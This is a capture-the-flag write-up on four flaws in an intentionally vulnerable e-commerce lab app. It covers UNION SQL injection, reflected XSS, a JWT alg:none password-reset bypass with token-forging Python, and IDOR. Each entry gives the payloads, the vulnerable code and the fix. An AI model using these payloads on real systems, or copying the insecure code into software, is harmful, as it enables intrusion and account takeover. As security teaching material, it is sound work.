# ScalerKart CTF — Vulnerability Writeups

---

## Writeup #1

### 1. Vulnerability Title
SQL Injection (UNION-Based) — Hidden Inventory Search

### 2. Description

SQL Injection occurs when user-supplied input is directly concatenated into a SQL query without sanitization or parameterized queries. The product search bar passes the `q` parameter raw into an f-string query:

```python
# app.py
results = db_fetchall(
    f"SELECT id, name, price, description FROM products WHERE name LIKE '%{q}%' OR description LIKE '%{q}%'"
)
```

Because there is no escaping or parameterization, an attacker can inject SQL syntax to modify the query's logic — specifically using a UNION SELECT to append rows from an entirely different table (`sellers`) into the results. The `sellers` table contains `recovery_code` values that are never meant to be visible to customers.

### 3. Steps to Reproduce

1. Log in as `customer1 / Customer1234!`
2. Navigate to the **Products** page → use the search bar
3. Enter the following payload in the search box:

```
%' UNION SELECT 1, recovery_code, 2, 3 FROM sellers --
```

4. Submit the search
5. The results page now shows rows from the `sellers` table — the `recovery_code` (a secret hex string) appears as a "product name", revealing data customers are never meant to see

**What the injected query becomes:**
```sql
SELECT id, name, price, description FROM products
WHERE name LIKE '%%' UNION SELECT 1, recovery_code, 2, 3 FROM sellers --
```

**Screenshot — SQL Injection PoC:**

![SQL Injection PoC](images/ss1_sqli.png)

### 4. Impact

- Extract all data from any database table: user passwords, emails, card details, order history
- Bypass authentication by dumping the users table and cracking hashes
- Enumerate the full DB schema via `sqlite_master`
- Modify or delete data if the DB user has write permissions
- Complete database takeover in a single HTTP request

### 5. Remediation

Replace f-string concatenation with parameterized queries:

```python
# SECURE:
results = db_fetchall(
    "SELECT id, name, price, description FROM products WHERE name LIKE ? OR description LIKE ?",
    (f"%{q}%", f"%{q}%")
)
```

Additional: Use ORM with proper query building; apply least-privilege DB user permissions.

### 6. CVSS v3.1 Score

| Metric | Value |
|--------|-------|
| Attack Vector | Network (N) |
| Attack Complexity | Low (L) |
| Privileges Required | Low (L) |
| User Interaction | None (N) |
| Scope | Unchanged (U) |
| Confidentiality Impact | High (H) |
| Integrity Impact | High (H) |
| Availability Impact | Low (L) |

**Score: 8.8 (High)**
Vector: `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:L`

---

## Writeup #2

### 1. Vulnerability Title
Reflected Cross-Site Scripting (XSS) — Brand Filter Parameter

### 2. Description

Reflected XSS occurs when user-supplied input from a request is echoed back in the response without HTML encoding, causing injected scripts to execute in the victim's browser.

The products page uses Jinja2's `| safe` filter on the `brand` parameter, which disables automatic HTML escaping:

```html
<!-- products.html -->
<input type="hidden" name="brand" value="{{ brand | safe }}">
```

Since `| safe` outputs the value verbatim, an attacker can break out of the `value=""` attribute and inject arbitrary `<script>` tags. The attacker submits this URL to the bot (via the Report Bug feature), and the bot (logged in as `customer2`) executes the script in their browser.

### 3. Steps to Reproduce

1. Log in as `customer1 / Customer1234!`
2. Craft the malicious URL — payload breaks out of the attribute context:

```
Payload: "><script>fetch('/proof/reflect_brand')</script>
```

Full URL:
```
http://localhost:3000/products?brand=%22%3E%3Cscript%3Efetch%28%27%2Fproof%2Freflect_brand%27%29%3C%2Fscript%3E
```

3. Submit this URL to the bot:

```
POST /support/report-bug
Content-Type: application/json

{"url": "http://localhost:3000/products?brand=%22%3E%3Cscript%3Efetch%28%27%2Fproof%2Freflect_brand%27%29%3C%2Fscript%3E"}
```

4. The bot (as `customer2`) visits the URL — the script executes in their browser, fetching `/proof/reflect_brand` with their session, triggering the flag

**What the victim's browser renders:**
```html
<input type="hidden" name="brand" value=""><script>fetch('/proof/reflect_brand')</script>">
```

**Screenshot — Reflected XSS PoC (script injected in page source):**

![Reflected XSS PoC - Page Source](images/ss2_xss01.png)

![Reflected XSS PoC - Alert Triggered](images/ss2_xss02.png)

### 4. Impact

- Session hijacking via `document.cookie` — full account takeover
- Credential harvesting by injecting fake login overlays
- Force authenticated actions on behalf of the victim (purchases, password changes)
- Malware delivery by redirecting victims to exploit pages

### 5. Remediation

Remove `| safe` — let Jinja2 auto-escape:

```html
<!-- SECURE: -->
<input type="hidden" name="brand" value="{{ brand }}">
```

Also: validate `brand` against a DB allowlist; add a strict Content-Security-Policy header.

### 6. CVSS v3.1 Score

| Metric | Value |
|--------|-------|
| Attack Vector | Network (N) |
| Attack Complexity | Low (L) |
| Privileges Required | Low (L) |
| User Interaction | Required (R) |
| Scope | Changed (C) |
| Confidentiality Impact | Low (L) |
| Integrity Impact | Low (L) |
| Availability Impact | None (N) |

**Score: 5.4 (Medium)**
Vector: `CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N`

---

## Writeup #3

### 1. Vulnerability Title
JWT Algorithm Confusion — alg:none Bypass in Password Reset

### 2. Description

JWTs consist of three Base64URL-encoded parts: header.payload.signature. The signature proves the payload is authentic. The alg:none vulnerability occurs when a server accepts tokens with no algorithm — meaning no signature is verified — so attackers can freely forge any payload.

The reset-password endpoint explicitly accepts unsigned tokens:

```python
# app.py
if alg.lower() == "none":
    # Intentionally accept alg:none — vulnerable by design
    payload = _json.loads(base64.urlsafe_b64decode(padded))
    alg_none = True
```

The server trusts the `user_id` inside an unsigned token, allowing an attacker to reset any user's password.

### 3. Steps to Reproduce

**Goal:** Reset seller1's password (user_id=2) without knowing their credentials.

**Step 1** — Get your own token to understand the payload structure:
```
POST /account/forgot-password
Content-Type: application/json
{"email": "customer1@scalerkart.test"}
```
Payload structure: `{"user_id": 1, "purpose": "reset", "exp": ...}`

**Step 2** — Forge a none-algorithm token for user_id=2:
```python
import base64, json

header  = base64.urlsafe_b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).rstrip(b"=").decode()
payload = base64.urlsafe_b64encode(json.dumps({"user_id":2,"purpose":"reset","exp":9999999999}).encode()).rstrip(b"=").decode()
forged_token = f"{header}.{payload}."   # empty signature
```

**Step 3** — Use the forged token:
```
POST /account/reset-password
Content-Type: application/json
{"token": "<forged_token>", "new_password": "hacked123!"}
```

Response: `{"status": "password reset"}` — seller1 is now compromised.

**Screenshot — JWT alg:none Bypass PoC:**

![JWT alg:none Bypass PoC](images/ss4_jwt.png)

### 4. Impact

- Full account takeover for any user — just supply their user_id (sequential integers)
- Privilege escalation — take over admin/seller accounts with zero credentials
- Mass account compromise — loop through all user_ids and reset every account
- Complete authentication system bypass

### 5. Remediation

Never accept alg:none — enforce HS256 only:

```python
# SECURE — always verify with HS256:
payload = jwt.decode(token_str, JWT_SECRET, algorithms=["HS256"])
# Remove the entire alg:none branch
```

Additional: Use single-use tokens stored in DB with a `used` flag; set 15-minute expiry; use opaque random tokens instead of JWTs for reset flows.

### 6. CVSS v3.1 Score

| Metric | Value |
|--------|-------|
| Attack Vector | Network (N) |
| Attack Complexity | Low (L) |
| Privileges Required | None (N) |
| User Interaction | None (N) |
| Scope | Unchanged (U) |
| Confidentiality Impact | High (H) |
| Integrity Impact | High (H) |
| Availability Impact | Low (L) |

**Score: 9.4 (Critical)**
Vector: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:L`

---

## Writeup #4

### 1. Vulnerability Title
Insecure Direct Object Reference (IDOR) — Order Detail API Endpoint

### 2. Description

IDOR (Broken Object Level Authorization) occurs when an application exposes internal object IDs in URLs and fails to verify the requesting user is authorized to access that specific object.

The HTML orders page filters by user_id (secure), but the API endpoint does not block unauthorized access:

```python
# app.py
@app.route("/api/orders/<int:order_id>")
@login_required
def api_order_detail(order_id):
    order = db_fetchone(
        "SELECT id, user_id, total, card_last4, shipping_address, created_at FROM orders WHERE id = ?",
        (order_id,),   # no user_id filter in WHERE clause
    )
    if order["user_id"] != session["user_id"]:
        report_solve("bola_orders")   # logs the flag but does NOT abort!
    return jsonify({...}), 200        # still returns data to unauthorized user
```

The developer added logging but forgot `abort(403)` — the full order data is still returned.

### 3. Steps to Reproduce

1. Log in as `customer1 / Customer1234!`
2. Visit `/orders` — note your order ID (e.g., `#1`)
3. Directly request another user's order:

```
GET http://localhost:3000/api/orders/2
```

4. Full order data of another customer is returned:

```json
{
  "order_id": 2,
  "total": 999.0,
  "card_last4": "1881",
  "shipping_address": "221B Baker Street, Bengaluru",
  "items": [{"name": "Yoga Mat", "quantity": 1, "price": 999.0}]
}
```

Simply incrementing the order ID scrapes the entire order database.

**Screenshot — IDOR PoC (accessing another user's order):**

![IDOR PoC](images/ss3_idor.png)

### 4. Impact

- PII exposure — shipping addresses and purchase history of all customers
- Financial data leak — card last-4 digits and order totals
- GDPR/DPDPA regulatory violations for exposing personal data
- Enables targeted phishing and social engineering using real order data

### 5. Remediation

Add hard authorization check before returning data:

```python
# SECURE:
if order["user_id"] != session["user_id"]:
    abort(403)   # STOP — return nothing

# Even better — filter in WHERE clause:
order = db_fetchone(
    "SELECT * FROM orders WHERE id = ? AND user_id = ?",
    (order_id, session["user_id"])
)
if order is None:
    abort(404)   # 404 regardless — doesn't reveal other orders exist
```

### 6. CVSS v3.1 Score

| Metric | Value |
|--------|-------|
| Attack Vector | Network (N) |
| Attack Complexity | Low (L) |
| Privileges Required | Low (L) |
| User Interaction | None (N) |
| Scope | Unchanged (U) |
| Confidentiality Impact | High (H) |
| Integrity Impact | None (N) |
| Availability Impact | None (N) |

**Score: 6.5 (Medium)**
Vector: `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`

---

## Summary

| Writeup | Vulnerability | CVSS Score | Severity |
|---------|--------------|------------|----------|
| #1 | SQL Injection (UNION-Based) | 8.8 | High |
| #2 | Reflected XSS (Brand Filter) | 5.4 | Medium |
| #3 | JWT alg:none Bypass | 9.4 | Critical |
| #4 | IDOR on Order API | 6.5 | Medium |
